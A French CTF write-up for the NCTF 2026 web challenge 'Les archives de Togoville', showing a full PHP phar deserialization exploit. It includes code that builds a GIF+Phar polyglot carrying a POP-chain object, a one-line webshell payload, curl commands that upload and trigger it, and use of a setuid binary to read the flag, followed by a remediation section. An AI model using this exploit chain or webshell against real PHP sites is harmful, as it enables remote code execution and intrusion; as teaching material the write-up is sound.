---
title: "NCTF 2026 : Les archives de Togoville (désérialisation phar)"
description: "Une fausse image qui est en réalité une archive Phar, et une désérialisation PHP au bout."
date: 2026-11-30 10:10:00 +0000
categories: [Writeups, NCTF 2026]
hidden: true
tags: [ctf, nctf, web]
---

## Résumé du challenge

| Attribut | Détails |
|:---|:---|
| **Événement** | NCTF 2026 (CTF national du Togo) |
| **Catégorie** | Web (easy, 100 pts) |
| **Flag** | `NCTF{e55ef24f68e24bc771f36a58}` |
| **Résolu par** | **5KY11D01** |

---

![The Archives of Togoville : aperçu](/assets/img/posts/nctf/nctf-togoville-01-brief.svg){: .shadow .rounded-10 }


### Write-up des archives de Togoville

L'énoncé : « La Direction des Archives Numériques de Togoville accepte des dépôts, mais seules de véritables images peuvent être déposées. Le sceau du roi Mlapa III est conservé à part. » Malgré son classement « easy », il enchaîne plusieurs notions avancées. Le plan : déposer une **fausse image** qui est en réalité un **Phar piégé**, puis forcer le serveur à l'ouvrir avec le wrapper **`phar://`**, ce qui **désérialise** notre objet et **écrit un webshell** ; avec le webshell on lance **`/readflag`** (setuid root) pour lire le flag protégé.

> L'URL d'instance ci-dessous est propre à chaque joueur et éphémère.
{: .prompt-info }

#### Étape 1 : explorer l'application

```bash
curl -s https://exnqeeubjzdtg4f6.t.ctf.tg/ | grep -iE 'form|input|href|action'
```

```html
<form action="/upload.php" method="POST" enctype="multipart/form-data">
  <input type="file" name="document">
</form>
<a href="/verify.php">Vérifier un dépôt</a>
```

`verify.php` prend un paramètre `source` (un chemin) et l'ouvre avec `getimagesize()`. Un `source=phar://...` déclenche la désérialisation : c'est notre point d'entrée. Les dépôts atterrissent dans `/uploads/` (`/var/www/html/uploads/`).

#### Étape 2 : le gadget (classes réutilisables)

Le code serveur expose deux classes :

```php
class DiskStore   { public $path; public $buffer; }
class RenderCache {
    public $dirty = true;
    public $store;
    public function __destruct() {
        if ($this->dirty) {
            file_put_contents($this->store->path, $this->store->buffer); // écriture arbitraire
        }
    }
}
```

Un `RenderCache` avec `dirty=true` et un `DiskStore` pointant vers un chemin et un contenu de webshell donne une **écriture de fichier arbitraire** au moment où l'objet est détruit.

#### Étape 3 : fabriquer le polyglotte GIF + Phar

`buildphar.php` :

```php
<?php
class DiskStore  { public $path; public $buffer; }
class RenderCache{ public $dirty = true; public $store; }

$p = new Phar('/tmp/exploit.phar');
$p->startBuffering();
// le stub commence par les magic bytes GIF pour tromper getimagesize()
$stub = "GIF89a" . pack("vv", 1, 1) . "\x00\x00\x00" . "<?php __HALT_COMPILER(); ?>";
$p->setStub($stub);

$ds = new DiskStore();
$ds->path   = '/var/www/html/uploads/sh.php';
$ds->buffer = '<?php echo "SHELLOK:"; system($_GET["c"]); ?>';
$rc = new RenderCache(); $rc->dirty = true; $rc->store = $ds;
$p->setMetadata($rc);          // l'objet piégé est dans les métadonnées

$p->addFromString('a.txt', 'x');
$p->stopBuffering();
```

Le construire (PHP interdit d'écrire des Phar par défaut), puis le copier en `.gif` :

```bash
php -d phar.readonly=0 buildphar.php
cp /tmp/exploit.phar /tmp/seal.gif
php -r 'var_dump(getimagesize("/tmp/seal.gif"));'   # -> image/gif (IMAGETYPE_GIF)
```

Le fichier est vu comme un vrai GIF tout en étant un Phar piégé.

#### Étapes 4-6 : upload, déclenchement, webshell

```bash
# upload
curl -s -F "document=@/tmp/seal.gif;type=image/gif" https://exnqeeubjzdtg4f6.t.ctf.tg/upload.php
# {"status":"ok","stored":"/uploads/seal.gif"}

# déclencher la désérialisation via phar:// -> __destruct écrit sh.php
curl -s "https://exnqeeubjzdtg4f6.t.ctf.tg/verify.php?source=phar:///var/www/html/uploads/seal.gif"

# lancer le webshell
curl -s "https://exnqeeubjzdtg4f6.t.ctf.tg/uploads/sh.php?c=id"
# SHELLOK:uid=33(www-data) ...
```

#### Étape 7 : lire le flag via `/readflag` (setuid root)

```bash
curl -s "https://exnqeeubjzdtg4f6.t.ctf.tg/uploads/sh.php?c=ls+-l+/readflag"
# SHELLOK:-rwsr-xr-x 1 root root 16880 /readflag    (le s = setuid, s'exécute en root)
curl -s "https://exnqeeubjzdtg4f6.t.ctf.tg/uploads/sh.php?c=/readflag"
# SHELLOK:NCTF{e55ef24f68e24bc771f36a58}
```

**Flag :** `NCTF{e55ef24f68e24bc771f36a58}`

#### La logique et les failles

La faille centrale est une **désérialisation d'objet PHP via le wrapper `phar://`** : le code appelle `getimagesize()` sur un chemin contrôlé par l'utilisateur, et toute opération système sur un chemin `phar://` désérialise automatiquement les métadonnées de l'archive. Le code expose aussi une **POP chain** prête à l'emploi : `RenderCache::__destruct()` fait `file_put_contents($store->path, $store->buffer)`, une écriture de fichier arbitraire entièrement pilotée par les propriétés d'un objet. La vérification « images uniquement » (`getimagesize`) est contournée par un **polyglotte GIF+Phar** : il commence par les magic bytes `GIF89a` tout en restant un Phar valide. L'élévation de privilèges finale repose sur le binaire **setuid root** `/readflag` : le webshell tourne en `www-data`, mais `/readflag` s'exécute en root.

#### Comment corriger toutes les failles

- **Ne jamais passer une entrée utilisateur à une fonction système acceptant `phar://`.** Mettre les chemins `source` en allow-list et bloquer les wrappers de flux.
- **Ne pas exposer de classes gadget.** Éviter tout effet de bord dangereux dans les méthodes magiques (`__destruct`, `__wakeup`) et ne jamais désérialiser de données non fiables.
- **Valider réellement les uploads.** `getimagesize` est insuffisant face aux polyglottes : re-encoder les images côté serveur, stocker les fichiers hors de la racine web, et interdire l'exécution dans le dossier d'upload.
- **Interdire l'exécution dans `/uploads/`** (config du serveur web), pour qu'un `sh.php` déposé ne s'exécute jamais.
- **Supprimer ou verrouiller le binaire setuid.** Un helper setuid root est un artefact de CTF ; appliquer le moindre privilège pour que le process web ne puisse jamais lire les secrets.


![The Archives of Togoville : exécution](/assets/img/posts/nctf/nctf-togoville-02-run.svg){: .shadow .rounded-10 }

---

*Challenge résolu par **5KY11D01***
